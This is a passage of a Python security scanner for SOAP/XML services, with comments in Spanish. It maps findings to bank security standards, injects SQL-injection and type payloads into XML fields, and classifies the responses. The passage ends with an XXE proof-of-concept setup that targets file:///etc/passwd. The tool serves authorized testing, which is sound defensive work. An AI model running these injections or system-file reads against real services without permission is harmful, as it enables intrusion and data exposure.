    "verbose-errors": ("Mensajes de error verbosos / divulgación de errores internos",
                       "STD-CSA-MCS-5.4.2.4"),
    "val-control-caracteres": ("Validación de Control de Caracteres",
                               "STD-SA-VDES-5.3.2.1, STD-SA-VDES-5.3.2.7"),
    "xpath-injection": ("Inyección XPath", "STD-CSA-INY-5.3.2.1"),
    "soapaction-spoofing": ("SOAPAction spoofing / Content-Type no validado",
                            "STD-CSA-CDA-5.1.2.1, STD-SA-API-5.11.2.2"),
    "xsd-validation-weak": ("Validación de esquema XSD débil o ausente",
                            "STD-CSA-INY-5.3.2.1, STD-SA-VDES-5.3.2.7"),
    "api-misconfiguration": ("Configuración de seguridad deficiente (API/servicio)",
                             "STD-CSA-MCS-5.4.2.3, STD-CSA-MCS-5.4.2.5"),
    "cors-misconfig": ("Configuración CORS insegura", "STD-CSA-MCS-5.4.2.3"),
    "hsts-missing": ("HSTS no aplicado", "STD-CSA-FC-5.2.2.4"),
}


def _catalog_id(phase: str, summary: str) -> str:
    """Determina la entrada del diccionario (id) para un hallazgo según su fase
    y su resumen (necesario porque fases como 'header'/'sqli'/'typecheck' generan
    varios tipos de hallazgo)."""
    s = (summary or "").lower()
    internal_kw = any(k in s for k in ("error interno", "divulg", "wmb", "cwf",
                                       "bip", "ora-", "traza", "stack"))
    if phase == "traversal":
        # Path traversal y listado de directorios comparten dominio/lineamiento
        # (CDA 5.1 / 5.1.2.4: bloquear listado y proteger archivos sensibles).
        return "path-traversal"
    if phase == "cmdi":
        return "command-injection"
    if phase == "sqli":
        return "verbose-errors" if internal_kw else "sqli"
    if phase == "typecheck":
        return "verbose-errors" if internal_kw else "val-control-caracteres"
    if phase == "timebased":
        return "sqli-blind"
    if phase == "xxe":
        return "xxe"
    if phase == "xpath":
        return "xpath-injection"
    if phase == "xslt":
        return "xslt-injection"
    if phase == "protocol":
        return "soapaction-spoofing"
    if phase == "structural":
        return "xsd-validation-weak"
    if phase == "wssec":
        return "ws-security-bypass"
    if phase == "header":
        if "strict-transport-security" in s or "hsts" in s:
            return "hsts-missing"
        if "cors" in s or "access-control" in s:
            return "cors-misconfig"
        if "x-frame-options" in s or "clickjack" in s:
            return "clickjacking"
        if "cabecera de seguridad" in s:
            return "security-headers-missing"
        if "divulgaci" in s or "x-powered" in s or "server" in s or "via" in s:
            return "api-misconfiguration"
        return "security-headers-missing"
    if phase in ("method", "methods"):
        return "api-misconfiguration"
    return ""


def catalog_entry(catalog: Dict[str, Tuple[str, str]], phase: str, summary: str) -> Tuple[str, str]:
    """Devuelve (Nombre, estandar) para un hallazgo. Usa el id resuelto por fase/
    resumen y lo busca en el catálogo (cargado de vulns.json o el por defecto)."""
    eid = _catalog_id(phase, summary)
    return catalog.get(eid, (eid or phase, ""))


# Dominios (sección 5.X, en MAYÚSCULA) por prefijo de estándar. El dominio de un
# lineamiento se deriva de su propio ID (STD-<EST>-<DOM>-5.x.y.z), así que basta
# el prefijo "STD-<EST>-<DOM>" para ubicarlo. Fuente: estándares CSA y SA del banco.
DOMAIN_NAMES: Dict[str, Tuple[str, str]] = {
    # CSA — Codificación Segura de Aplicaciones
    "STD-CSA-CDA": ("5.1", "Control de Accesos"),
    "STD-CSA-FC": ("5.2", "Falla Criptográfica"),
    "STD-CSA-INY": ("5.3", "Inyección"),
    "STD-CSA-MCS": ("5.4", "Mala Configuración de Seguridad"),
    "STD-CSA-CVD": ("5.5", "Componentes Vulnerables y Deprecados"),
    "STD-CSA-FAI": ("5.6", "Fallas de Autenticación e Identificación"),
    "STD-CSA-FISD": ("5.7", "Fallas de Integridad en Software y Datos"),
    "STD-CSA-IMRL": ("5.8", "Insuficiente Monitoreo o Registro de Logs"),
    "STD-CSA-SSRF": ("5.9", "Server Side Request Forgery"),
    # SA — Seguridad de Aplicaciones
    "STD-SA-CPD": ("5.1", "Configuraciones por Defecto"),
    "STD-SA-MDS": ("5.2", "Manejo de Información Sensible"),
    "STD-SA-VDES": ("5.3", "Validación de Datos de Entrada y Salida"),
    "STD-SA-CDD": ("5.4", "Cifrado de Datos"),
    "STD-SA-ADU": ("5.5", "Autenticación de Usuarios"),
    "STD-SA-PAU": ("5.6", "Procesos de Autorización de Usuarios"),
    "STD-SA-LDS": ("5.7", "Logs del Sistema"),
    "STD-SA-ADS": ("5.8", "Arquitectura de Seguridad"),
    "STD-SA-CD": ("5.9", "Certificados Digitales"),
    "STD-SA-GQL": ("5.10", "GraphQL"),
    "STD-SA-API": ("5.11", "APIs"),
    "STD-SA-ANE": ("5.14", "Anexos"),
}


def domain_label(estandar: str) -> str:
    """Deriva el/los dominio(s) a partir de los IDs de lineamiento de 'estandar'.
    Ej.: 'STD-CSA-CDA-5.1.2.4' -> 'STD-CSA-CDA 5.1 CONTROL DE ACCESOS'."""
    labels, seen = [], set()
    for sid in re.split(r"[;,]\s*", estandar or ""):
        m = re.match(r"(STD-[A-Z]+-[A-Z]+)-\d", sid.strip())
        if not m:
            continue
        prefix = m.group(1)
        if prefix in seen:
            continue
        seen.add(prefix)
        num, name = DOMAIN_NAMES.get(prefix, ("", ""))
        labels.append(f"{prefix} {num} {name.upper()}".strip() if name else prefix)
    return "; ".join(labels)


# Descripción (resumen breve) de cada lineamiento, por ID completo. Se usa para
# que la columna "estandar" muestre "ID Descripción" (p. ej.
# "STD-CSA-CDA-5.1.2.4 Desactivar listado de directorios y proteger archivos
# sensibles"). Fuente: catálogo de estándares CSA y SA del banco.
LINEAMIENTO_DESC: Dict[str, str] = {
    # CSA 5.1 Control de Accesos
    "STD-CSA-CDA-5.1.2.1": "Implementar controles de acceso en servidor o API",
    "STD-CSA-CDA-5.1.2.2": "Configurar CORS adecuadamente",
    "STD-CSA-CDA-5.1.2.3": "Aplicar menor privilegio en consultas",
    "STD-CSA-CDA-5.1.2.4": "Desactivar listado de directorios y proteger archivos sensibles",
    "STD-CSA-CDA-5.1.2.5": "Limitar peticiones con WAF, rate limits y CAPTCHA",
    "STD-CSA-CDA-5.1.2.6": "Controlar privilegios del rol contenido en el token",
    "STD-CSA-CDA-5.1.2.7": "Verificar firma de tokens para evitar manipulación",
    "STD-CSA-CDA-5.1.2.8": "Invalidar y eliminar tokens tras cierre de sesión",
    "STD-CSA-CDA-5.1.2.9": "Definir TTL de 10 minutos para tokens de acceso",
    "STD-CSA-CDA-5.1.2.10": "Obligar autenticación y redireccionar a login",
    # CSA 5.2 Falla Criptográfica
    "STD-CSA-FC-5.2.2.1": "Evitar almacenar datos sensibles innecesarios o aplicar enmascaramiento/cifrado",
    "STD-CSA-FC-5.2.2.2": "Aplicar cifrado TDE para datos en reposo",
    "STD-CSA-FC-5.2.2.3": "Usar algoritmos criptográficos fuertes y vigentes",
    "STD-CSA-FC-5.2.2.4": "Cifrar datos en tránsito con TLS 1.3 y HSTS",
    "STD-CSA-FC-5.2.2.5": "Desactivar caché en respuestas con datos sensibles",
    "STD-CSA-FC-5.2.2.6": "Usar UUID v4 para valores aleatorios seguros",
    # CSA 5.3 Inyección
    "STD-CSA-INY-5.3.2.1": "Validar entradas de datos del usuario",
    "STD-CSA-INY-5.3.2.2": "Codificar a UTF-8 antes de filtrar y validar",
    "STD-CSA-INY-5.3.2.3": "Usar consultas parametrizadas (prepared statements)",
    "STD-CSA-INY-5.3.2.4": "Emplear ORMs actualizados y seguros",
    "STD-CSA-INY-5.3.2.5": "Limitar tamaño de página y usar LIMIT en consultas",
    "STD-CSA-INY-5.3.2.6": "Usar APIs seguras en frontend contra XSS",
    "STD-CSA-INY-5.3.2.7": "Escapar caracteres especiales en respuestas XML/JSON",
    "STD-CSA-INY-5.3.2.8": "Implementar CSP para mitigar XSS",
    "STD-CSA-INY-5.3.2.9": "Verificar archivos cargados, tamaño y formato",
    # CSA 5.4 Mala Configuración de Seguridad
    "STD-CSA-MCS-5.4.2.1": "Usar CSP con orígenes mínimos y evitar '*'",
    "STD-CSA-MCS-5.4.2.2": "Usar X-Frame-Options en aplicaciones legacy",
    "STD-CSA-MCS-5.4.2.3": "Configurar CORS con orígenes mínimos y evitar '*'",
    "STD-CSA-MCS-5.4.2.4": "Controlar errores con mensajes genéricos",
    "STD-CSA-MCS-5.4.2.5": "Evitar configuraciones por defecto en producción",
    # CSA 5.5 Componentes Vulnerables y Deprecados
    "STD-CSA-CVD-5.5.2.1": "Eliminar dependencias no necesarias en producción",
    "STD-CSA-CVD-5.5.2.2": "Evitar componentes con CVE conocidas",
    "STD-CSA-CVD-5.5.2.3": "Usar manejadores de paquetes",
    "STD-CSA-CVD-5.5.2.4": "Evitar repositorios no oficiales",
    "STD-CSA-CVD-5.5.2.5": "No usar librerías deprecadas",
    # CSA 5.6 Fallas de Autenticación e Identificación
    "STD-CSA-FAI-5.6.2.1": "No autocompletar credenciales y ofuscar campos de contraseña",
    "STD-CSA-FAI-5.6.2.2": "Usar CAPTCHA para validación de usuarios",
    "STD-CSA-FAI-5.6.2.3": "Usar protocolos robustos como OAuth o SAML 2",
    "STD-CSA-FAI-5.6.2.4": "Almacenar tokens de forma segura en session storage",
    "STD-CSA-FAI-5.6.2.5": "No pasar identificadores de sesión en URLs",
    "STD-CSA-FAI-5.6.2.6": "Cerrar sesión tras 2 minutos de inactividad",
    # CSA 5.7 Fallas de Integridad en Software y Datos
    "STD-CSA-FISD-5.7.2.1": "Validar integridad de recursos de código",
    "STD-CSA-FISD-5.7.2.2": "Verificar vigencia y autoridad de certificados HTTPS",
    "STD-CSA-FISD-5.7.2.3": "Deserializar únicamente clases definidas",
    "STD-CSA-FISD-5.7.2.4": "Revisar código mediante pull request",
    # CSA 5.8 Insuficiente Monitoreo o Registro de Logs
    "STD-CSA-IMRL-5.8.2.1": "Registrar entradas y salidas en logs transaccionales",
    "STD-CSA-IMRL-5.8.2.2": "Registrar eventos de negocio en logs de auditoría",
    "STD-CSA-IMRL-5.8.2.3": "Generar logs legibles y accesibles",
    "STD-CSA-IMRL-5.8.2.4": "Registrar acciones con el usuario en sesión",
    # CSA 5.9 Server Side Request Forgery
    "STD-CSA-SSRF-5.9.2.1": "No usar URLs externas no controladas",
    "STD-CSA-SSRF-5.9.2.2": "Evitar redirecciones HTTP a servicios no autorizados",
    "STD-CSA-SSRF-5.9.2.3": "Implementar token CSRF de un solo uso",
    # SA 5.3 Validación de Datos de Entrada y Salida
    "STD-SA-VDES-5.3.2.1": "Validar longitud de datos para evitar desbordamiento de memoria",
    "STD-SA-VDES-5.3.2.2": "Controlar parámetros enviados a pantallas emergentes",
    "STD-SA-VDES-5.3.2.3": "No invocar páginas con sentencias JavaScript inline",
    "STD-SA-VDES-5.3.2.4": "Manejar errores en front-end sin exponer información interna",
    "STD-SA-VDES-5.3.2.5": "Usar catálogos parametrizados y no valores hardcodeados",
    "STD-SA-VDES-5.3.2.6": "Eliminar archivos confidenciales del servidor",
    "STD-SA-VDES-5.3.2.7": "Validar todos los datos en el backend según estándares",
    "STD-SA-VDES-5.3.2.8": "Evitar palabras reservadas en nombres de objetos",
    # SA 5.2 Manejo de Información Sensible (referenciados en validaciones)
    "STD-SA-MDS-5.2.2.3": "Enmascarar objetos e información sensible",
    # SA 5.7 Logs del Sistema (referenciados en validaciones)
    "STD-SA-LDS-5.7.2.2": "Alinear logs con el estándar de codificación segura",
    # SA 5.11 APIs
    "STD-SA-API-5.11.1": "Aplicar medidas contra autenticación rota en APIs",
    "STD-SA-API-5.11.2": "Prevenir alteración de lógica de negocio por el cliente",
    "STD-SA-API-5.11.2.1": "Evitar manipulación de propiedades no autorizadas",
    "STD-SA-API-5.11.2.2": "No permitir funciones del servidor modificables por el cliente",
    "STD-SA-API-5.11.3.3": "Validar solicitudes del lado del servidor",
}


def lineamiento_text(estandar: str) -> str:
    """Convierte 'STD-...-x, STD-...-y' en 'ID descripción; ID descripción'."""
    out = []
    for sid in re.split(r"[;,]\s*", estandar or ""):
        sid = sid.strip()
        if not sid:
            continue
        desc = LINEAMIENTO_DESC.get(sid)
        out.append(f"{sid} {desc}" if desc else sid)
    return "; ".join(out)


def load_catalog(path: str) -> Dict[str, Tuple[str, str]]:
    """Carga un vulns.json del plugin -> {id: (name, 'STD-..., STD-...')}."""
    import json
    with open(path, encoding="utf-8-sig") as f:
        data = json.load(f)
    cat: Dict[str, Tuple[str, str]] = {}
    for e in data.get("entries", []):
        eid = e.get("id")
        if not eid:
            continue
        cat[eid] = (e.get("name", eid), ", ".join(e.get("standardIds", []) or []))
    return cat


# Orden y nombre visible de cada fase para el "Resumen de pruebas realizadas".
PHASE_DISPLAY: List[Tuple[str, str]] = [
    ("method", "Métodos HTTP"),
    ("header", "Cabeceras / configuración"),
    ("traversal", "Path Traversal"),
    ("xxe", "XXE (XML External Entity)"),
    ("cmdi", "Inyección de comandos (RCE)"),
    ("sqli", "Inyección SQL"),
    ("typecheck", "Validación de caracteres/tipo"),
    ("xpath", "XPath injection"),
    ("protocol", "SOAPAction / Content-Type"),
    ("structural", "Validación de esquema XSD"),
    ("wssec", "WS-Security"),
    ("xslt", "XSLT injection"),
    ("timebased", "Inyección ciega (tiempo)"),
]


def build_test_summary(phase_sent: Dict[str, int],
                       findings: List[dict]) -> List[Tuple[str, int, int]]:
    """Devuelve [(nombre_fase, pruebas_enviadas, efectivos)] por fase ejecutada,
    para el 'Resumen de pruebas realizadas' del informe."""
    from collections import Counter
    found = Counter(f.get("phase", "") for f in findings)
    out = []
    for key, name in PHASE_DISPLAY:
        sent = int(phase_sent.get(key, 0))
        eff = int(found.get(key, 0))
        if sent or eff:
            out.append((name, sent, eff))
    return out


def _sanitize_text(s: str) -> Tuple[str, int]:
    """
    Deja el texto LEGIBLE para el informe: conserva saltos de línea y tabulados,
    ASCII imprimible y caracteres Unicode imprimibles (acentos, ñ, símbolos);
    reemplaza por '.' los caracteres de control no imprimibles (NUL, DEL, bytes
    de control C0/C1) que no aportan al análisis y corrompen el CSV.
    Devuelve (texto_saneado, nº de caracteres de control reemplazados).
    """
    out = []
    ctrl = 0
    for ch in s:
        o = ord(ch)
        if ch in "\n\t" or 0x20 <= o <= 0x7E or o >= 0xA0:
            out.append(ch)
        else:
            out.append(".")
            ctrl += 1
    return "".join(out), ctrl


def _resp_snippet(res: "Result", limit: int = 3000) -> str:
    """
    Extracto LEGIBLE del cuerpo de la respuesta del microservicio para el informe,
    para poder verificar/triar cada hallazgo (p. ej. ver el ORA-#### o el Fault
    404). Sanea caracteres no imprimibles, detecta respuestas binarias y avisa de
    posibles problemas de codificación. Se trunca a `limit` caracteres.
    """
    if getattr(res, "error", ""):
        return f"(sin respuesta: {res.error})"
    body = (getattr(res, "body_text", "") or "")
    if not body.strip():
        return "(cuerpo no capturado)"

    cleaned, ctrl = _sanitize_text(body)
    # Respuesta no textual (binaria): proporción alta de caracteres de control
    # (con un piso de tamaño para no confundir una respuesta corta y legible que
    # traiga algún byte de control suelto) => no se transcribe, para no volcar
    # basura ilegible al CSV.
    if len(body) >= 64 and ctrl / len(body) > 0.20:
        return (f"(respuesta binaria / no textual: {len(body)} caracteres, "
                f"{ctrl} no imprimibles; no se transcribe)")
    # Problema de codificación: exceso de caracteres de reemplazo Unicode (�),
    # típico cuando el charset declarado no coincide con el real.
    repl = cleaned.count("�")
    enc_warn = (" [AVISO: posible codificación incorrecta; caracteres no "
                "decodificables en la respuesta]") if (len(cleaned) and
                repl / len(cleaned) > 0.10) else ""

    cleaned = cleaned.strip()
    if len(cleaned) > limit:
        cleaned = cleaned[:limit] + f" ... [truncado; {len(body)} caracteres en total]"
    return cleaned + enc_warn


def _internal_error_evidence(body_text: str) -> str:
    """Devuelve la descripción del primer error interno divulgado, o ''."""
    if not body_text:
        return ""
    for rx, desc in INTERNAL_ERROR_SIGNATURES:
        if re.search(rx, body_text, re.IGNORECASE):
            return desc
    return ""


def sqli_false_variant(payload: str) -> Optional[str]:
    """
    Deriva una contraparte 'falsa' de un payload SQLi para la comparación
    booleana (p. ej. '1'='1 -> '1'='2). Devuelve None si no se puede derivar;
    en ese caso la detección se hace solo por error o contra la baseline.
    """
    for a, b in [("'1'='1", "'1'='2"), ('"1"="1', '"1"="2'),
                 ("1=1", "1=2"), ("'a'='a", "'a'='b")]:
        if a in payload:
            return payload.replace(a, b)
    return None


def build_tag_injections(req: ParsedRequest,
                         only_tags: Optional[List[str]] = None,
                         sqli_payloads: Optional[List[str]] = None,
                         type_payloads: Optional[List[str]] = None) -> List[dict]:
    """
    Recorre los valores de las etiquetas del body XML/SOAP (en <headerIn>,
    <bodyIn> o cualquier elemento con texto) y genera casos de prueba:
      - SQLi: por cada payload, inyecta el valor y (si se puede derivar) su
        contraparte falsa, para comparación diferencial y detección por error.
      - Validación de tipo: si el valor original es numérico, inyecta cada
        payload de tipo (letras/símbolos) para comprobar si el campo los acepta.
    Los payloads provienen de las listas dadas (o las por defecto / archivos).
    Conserva el resto del body y el método originales.
    only_tags: nombres de etiqueta (sin namespace) a probar; None = todas.
    """
    cases: List[dict] = []
    body_text = req.body.decode("utf-8", "replace") if req.body else ""
    if "<" not in body_text:
        return cases

    sqli_list = sqli_payloads or DEFAULT_SQLI_PAYLOADS
    type_list = type_payloads or DEFAULT_TYPE_PAYLOADS
    only = {t.lower() for t in only_tags} if only_tags else None
    # Elementos hoja con texto: <tag ...>valor</tag> (valor sin < ni >).
    pattern = re.compile(r"(<([A-Za-z_][\w:.-]*)(?:\s[^>]*)?>)([^<>]+)(</\2\s*>)")

    group = 0
    for m in pattern.finditer(body_text):
        value = m.group(3)
        if not value.strip():
            continue
        tag_bare = m.group(2).split(":")[-1]
        if only and tag_bare.lower() not in only:
            continue

        s3, e3 = m.start(3), m.end(3)

        def repl(newval: str) -> bytes:
            return (body_text[:s3] + newval + body_text[e3:]).encode("utf-8")

        is_numeric = bool(re.fullmatch(r"\s*-?\d+\s*", value))
        group += 1

        # --- SQLi: un "grupo" por (etiqueta, payload) ---
        for pi, payload in enumerate(sqli_list):
            cases.append({"tag": tag_bare, "group": group, "pi": pi,
                          "kind": "sqli_true", "value": payload, "body": repl(payload),
                          "original": value, "numeric": is_numeric, "method": req.method})
            false_p = sqli_false_variant(payload)
            if false_p is not None:
                cases.append({"tag": tag_bare, "group": group, "pi": pi,
                              "kind": "sqli_false", "value": false_p,
                              "body": repl(false_p), "original": value,
                              "numeric": is_numeric, "method": req.method})

        # --- Caracteres especiales / validación de tipo: en TODOS los campos ---
        # (números, letras, símbolos y strings gigantes). En campos numéricos
        # sirve para validar el tipo; en cualquier campo, para provocar y detectar
        # errores internos / overflow (divulgación de información).
        for ti, payload in enumerate(type_list):
            cases.append({"tag": tag_bare, "group": group, "pi": ti,
                          "kind": "type", "value": payload, "body": repl(payload),
                          "original": value, "numeric": is_numeric, "method": req.method})

    return cases


def _sql_error(body_text: str) -> str:
    """Devuelve la primera firma de error SQL encontrada en el body, o ''."""
    for rx in SQLI_ERROR_SIGNATURES:
        m = re.search(rx, body_text, re.IGNORECASE)
        if m:
            return m.group(0)
    return ""


def classify_sqli(tag: str, payload: str, true_res: Result,
                  false_res: Optional[Result],
                  baseline: Result) -> Tuple[str, List[str], str, str, str]:
    """
    Analiza un payload SQLi sobre una etiqueta.
    Devuelve (nivel, notas, justificación, remediación, evidencia).
      - Error SQL en la respuesta  => ALTO (SQLi basada en error).
      - Si hay contraparte falsa: respuesta verdadera != falsa => ALTO/MEDIO.
      - Si NO hay contraparte: respuesta != baseline (status) => MEDIO (sospecha).
    """
    fix = ("Usar consultas parametrizadas / sentencias preparadas; no concatenar "
           "entrada del usuario en SQL; validar y tipar la entrada (p. ej. rechazar "
           "no numéricos en campos numéricos); aplicar el mínimo privilegio en la BD.")

    if true_res.error:
        return "error", [true_res.error], "", "", ""

    # 1) SQLi basada en error: SOLO si hay una firma de motor SQL real en la
    #    respuesta (ORA-, SQL syntax, etc.). Un SOAP Fault genérico o un error de
    #    validación de esquema (XSD / "Validation error" / cvc-datatype) NO es SQLi.
    err = _sql_error(true_res.body_text) or _sql_error(false_res.body_text if false_res else "")
    if err:
        notes = [f"SQLi (error) en <{tag}>: el payload provocó un error de motor SQL."]
        why = (f"La etiqueta <{tag}> es vulnerable a inyección SQL: el payload "
               f"\"{payload}\" provocó que el servidor devolviera un error de base de "
               f"datos (\"{err}\"), lo que revela que la entrada se concatena en una "
               f"consulta SQL sin sanitizar.")
        return "high", notes, why, fix, err

    # 1b) El payload NO provocó un error de sintaxis SQL, pero la respuesta sí
    #     divulga un error interno/de BD (p. ej. ORA-00001 unique constraint,
    #     stack trace, WMB-####). Eso NO confirma inyección (la consulta usa
    #     parámetros/bind y el error es de datos o del middleware), pero sí es
    #     DIVULGACIÓN DE INFORMACIÓN => BAJO, no ALTO.
    ie = _internal_error_evidence(true_res.body_text)
    if ie:
        notes = [f"<{tag}>: el payload no causó error de sintaxis SQL, pero la "
                 f"respuesta divulga un error interno/de BD ({ie})."]
        why = (f"La etiqueta <{tag}> con el payload \"{payload}\" no rompió la gramática "
               f"SQL (sin error de sintaxis), por lo que no hay indicio de inyección; "
               f"la consulta parece usar parámetros/bind. Sin embargo, el servicio "
               f"devolvió un error interno/de base de datos ({ie}), lo que es "
               f"divulgación de información (revela motor y esquema).")
        fix = ("Devolver errores genéricos al cliente y registrar el detalle solo en "
               "logs del servidor; mantener el uso de consultas parametrizadas.")
        return "low", notes, why, fix, ie

    # Si la respuesta es un SOAP Fault / error de validación, el payload fue
    # RECHAZADO (no llegó a ninguna consulta SQL) => no es SQLi.
    t_fault = _is_soap_fault(true_res.body_text) or _is_validation_error(true_res.body_text)
    if t_fault:
        return "info", [f"<{tag}>: el payload fue rechazado por el servicio "
                        f"(SOAP Fault / validación de esquema); no es indicio de SQLi."], "", "", ""

    # 2) SQLi booleana: verdadero vs falso (si existe la contraparte y NINGUNO
    #    es un Fault/validación: comparar sólo respuestas que el servicio procesó).
    f_fault = bool(false_res) and (_is_soap_fault(false_res.body_text)
                                   or _is_validation_error(false_res.body_text))
    if false_res and not false_res.error and not f_fault:
        st_t = true_res.status or 0
        st_f = false_res.status or 0
        len_t, len_f = true_res.length, false_res.length
        ratio = (len_t / max(len_f, 1)) if (len_t and len_f) else 1.0
        status_diff = st_t != st_f
        len_diff = ratio > 1.5 or ratio < 0.66
        if status_diff or len_diff:
            det = (f"status {st_t} vs {st_f}" if status_diff
                   else f"tamaño {len_t} vs {len_f} bytes")
            notes = [f"SQLi (booleana) en <{tag}>: condición verdadera difiere de la "
                     f"falsa ({det})."]
            why = (f"La etiqueta <{tag}> responde de forma distinta a la condición "
                   f"verdadera (\"{payload}\") y a su contraparte falsa ({det}), "
                   f"comportamiento característico de inyección SQL booleana: la "
                   f"condición inyectada altera el resultado de la consulta.")
            level = "high" if status_diff else "medium"
            return level, notes, why, fix, det

    # 3) Sin contraparte falsa: comparación contra la baseline (más débil).
    elif false_res is None and baseline and not baseline.error:
        st_t = true_res.status or 0
        st_b = baseline.status or 0
        if st_t != st_b:
            det = f"status {st_t} vs baseline {st_b}"
            notes = [f"SQLi (sospecha) en <{tag}>: el payload cambió el status ({det})."]
            why = (f"La etiqueta <{tag}> cambió el código de respuesta al inyectar "
                   f"\"{payload}\" ({det}); posible inyección SQL. Requiere confirmación "
                   f"manual.")
            return "medium", notes, why, fix, det

    return "info", [f"<{tag}>: sin evidencia de SQLi."], "", "", ""


def classify_type(tag: str, res: Result, baseline: Result,
                  original: str, is_numeric: bool = True, injected: str = ""
                  ) -> Tuple[str, List[str], str, str, str]:
    """
    Analiza la inyección de caracteres especiales en un campo:
      1) Si la respuesta divulga un ERROR INTERNO (broker, stack trace, overflow)
         => BAJO (divulgación de información), en CUALQUIER campo.
      2) Si el campo es NUMÉRICO y aceptó letras/símbolos (2xx, sin error)
         => MEDIO (validación de tipo débil).
    """
    if res.error:
        return "error", [res.error], "", "", ""

    # 1) Divulgación de error interno (cualquier campo). No confundir con la
    #    validación de esquema (XSD), que es un rechazo esperado.
    ie = _internal_error_evidence(res.body_text)
    if ie:
        notes = [f"<{tag}>: el payload provocó un error interno divulgado ({ie})."]
        why = (f"La etiqueta <{tag}> provocó que el servicio devolviera un error interno "
               f"o traza que revela componentes del backend ({ie}). Es divulgación de "
               f"información: facilita al atacante identificar la plataforma, versiones y "
               f"posibles fallos (p. ej. overflow de longitud de campo).")
        fix = ("Devolver al cliente errores genéricos y sin detalle técnico; registrar la "
               "traza/código interno solo en logs del servidor; validar longitud y tipo de "
               "entrada en el borde para evitar errores del backend.")
        return "low", notes, why, fix, ie

    code = res.status or 0
    base_code = baseline.status or 0
    # Un SOAP Fault o error de validación de esquema (XSD) = entrada rechazada
    # (validación correcta) => NO es hallazgo.
    if _is_soap_fault(res.body_text) or _is_validation_error(res.body_text):
        return "info", [f"<{tag}>: entrada rechazada por el servicio "
                        f"(SOAP Fault / validación de esquema)."], "", "", ""

    # 2) Validación de tipo: SOLO en campos numéricos y SOLO cuando el valor
    #    inyectado contiene letras/símbolos (un '-1' o '0' siguen siendo numéricos).
    inj_non_numeric = bool(injected) and bool(re.search(r"[^\d\s.+-]", injected))
    if is_numeric and inj_non_numeric:
        err = _sql_error(res.body_text)
        accepted = code < 400 and not err
        if accepted and base_code < 400:
            notes = [f"<{tag}>: el campo numérico aceptó entrada no numérica "
                     f"(valor original '{original}', status {code})."]
            why = (f"La etiqueta <{tag}> traía un valor numérico ('{original}') pero el "
                   f"servicio aceptó (status {code}) una entrada con letras/símbolos sin "
                   f"rechazarla, lo que indica falta de validación de tipo. Nota: si por "
                   f"diseño el campo es string, puede ser esperado; confirmar contra el XSD.")
            fix = ("Validar el tipo y formato de cada campo en el servidor (rechazar no "
                   "numéricos en campos numéricos) con listas blancas o esquemas XSD; "
                   "no confiar en la validación de cliente.")
            return "medium", notes, why, fix, f"status {code}"

    return "info", [f"<{tag}>: sin anomalía (status {code})."], "", "", ""


# =========================================================================== #
#  PRUEBAS ESPECÍFICAS DE GATEWAY XML / MIDDLEWARE (DataPower, IIB/ACE, WAS)
#  Cada fase trae su PoC no destructiva (solo lectura) para EVIDENCIAR la
#  explotabilidad, y confirma por FIRMA para minimizar falsos positivos.
# =========================================================================== #

# Firmas de error de parser XPath / XSLT / DTD (confirmación + divulgación).
XPATH_ERROR_SIGNATURES = [
    r"XP(ST|TY|DY)\d{4}", r"net\.sf\.saxon", r"\bSaxon\b",
    r"javax\.xml\.xpath", r"org\.apache\.xpath", r"XPathException",
    r"MalformedXPath", r"Invalid XPath", r"com\.ibm\.xml\.xpath",
    r"unexpected token.*XPath", r"A location path was expected",
]
XSLT_ERROR_SIGNATURES = [
    r"XT(DE|SE|MM|TE)\d{4}", r"net\.sf\.saxon", r"Saxonica",
    r"TransformerException", r"javax\.xml\.transform", r"com\.ibm\.xml\.xci",
    r"Error.*stylesheet", r"XSLTProcessor",
]
# Cadenas que revelan que un procesador XSLT EJECUTÓ la transformación.
XSLT_VENDOR_SIGNATURES = [
    r"\bSAXON\b", r"Saxonica", r"\bXalan\b", r"libxslt",
    r"Microsoft-XSLT", r"\bXmlPrime\b", r"http://www\.w3\.org/1999/XSL/Transform",
]
# Rastros de que un parser PROCESÓ (o rechazó) un DTD/entidad externa.
XML_DTD_SIGNATURES = [
    r"DOCTYPE is disallowed", r"DTD[^.]{0,40}(prohibit|not allowed|disallow)",
    r"external entit", r"entity.*(not.*(defined|permitted|allowed)|reference)",
    r"must not declare", r"DOCTYPE.*not.*allowed", r"Entity .* was referenced",
]


def _first_match(body_text: str, patterns: List[str]) -> str:
    """Devuelve el primer fragmento que matchea alguno de los patrones, o ''."""
    if not body_text:
        return ""
    for rx in patterns:
        m = re.search(rx, body_text, re.IGNORECASE)
        if m:
            return m.group(0)
    return ""


def _request_accepted(res: Result) -> bool:
    """
    True si el servicio PROCESÓ la petición: 2xx/3xx, sin SOAP Fault ni error de
    validación de esquema. Es el discriminador central de varias fases: si una
    petición manipulada (seguridad inválida, estructura rota, Content-Type ajeno)
    sigue siendo 'aceptada', hay una debilidad de validación/enforcement.
    """
    if res.error:
        return False
    code = res.status or 0
    if code >= 400:
        return False
    if _is_soap_fault(res.body_text) or _is_validation_error(res.body_text):
        return False
    return True


def _first_leaf(body_text: str):
    """Primer elemento hoja <tag>valor</tag> con texto no vacío. Devuelve el match o None."""
    for m in re.finditer(r"(<([A-Za-z_][\w:.-]*)(?:\s[^>]*)?>)([^<>]+)(</\2\s*>)", body_text):
        if m.group(3).strip():
            return m
    return None


def _iter_leaves(body_text: str, only=None, limit: int = 20):
    """Itera (tag_bare, start_valor, end_valor, valor) de los elementos hoja con texto."""
    out = []
    for m in re.finditer(r"(<([A-Za-z_][\w:.-]*)(?:\s[^>]*)?>)([^<>]+)(</\2\s*>)", body_text):
        if not m.group(3).strip():
            continue
        tag_bare = m.group(2).split(":")[-1]
        if only and tag_bare.lower() not in only:
            continue
        out.append((tag_bare, m.start(3), m.end(3), m.group(3)))
        if len(out) >= limit:
            break
    return out


# --------------------------------------------------------------------------- #
#  1) XXE — XML External Entity (PoC: lectura de archivo del sistema)
# --------------------------------------------------------------------------- #
FIX_XXE = ("Deshabilitar el procesamiento de DTD/entidades externas en el parser "
           "XML (p. ej. FEATURE_SECURE_PROCESSING, disallow-doctype-decl, "
           "XMLConstants.ACCESS_EXTERNAL_DTD=''); en DataPower, usar 'XML Manager' "
           "con validación estricta y rechazar DOCTYPE en el Firewall/MPGW.")

# Archivos canario (solo lectura). La entidad canario confirma que el parser
# expande entidades DTD aunque las externas estén bloqueadas (XXE probable).
XXE_CANARY = "XXE_PoC_7Z3K"
# Objetivos de lectura (solo lectura, no destructivos). Los marcados con firma en
# FILE_LEAK_SIGNATURES se confirman automáticamente por contenido (=> CRÍTICA).
XXE_FILES = [
    ("file:///etc/passwd", "/etc/passwd (Unix)"),
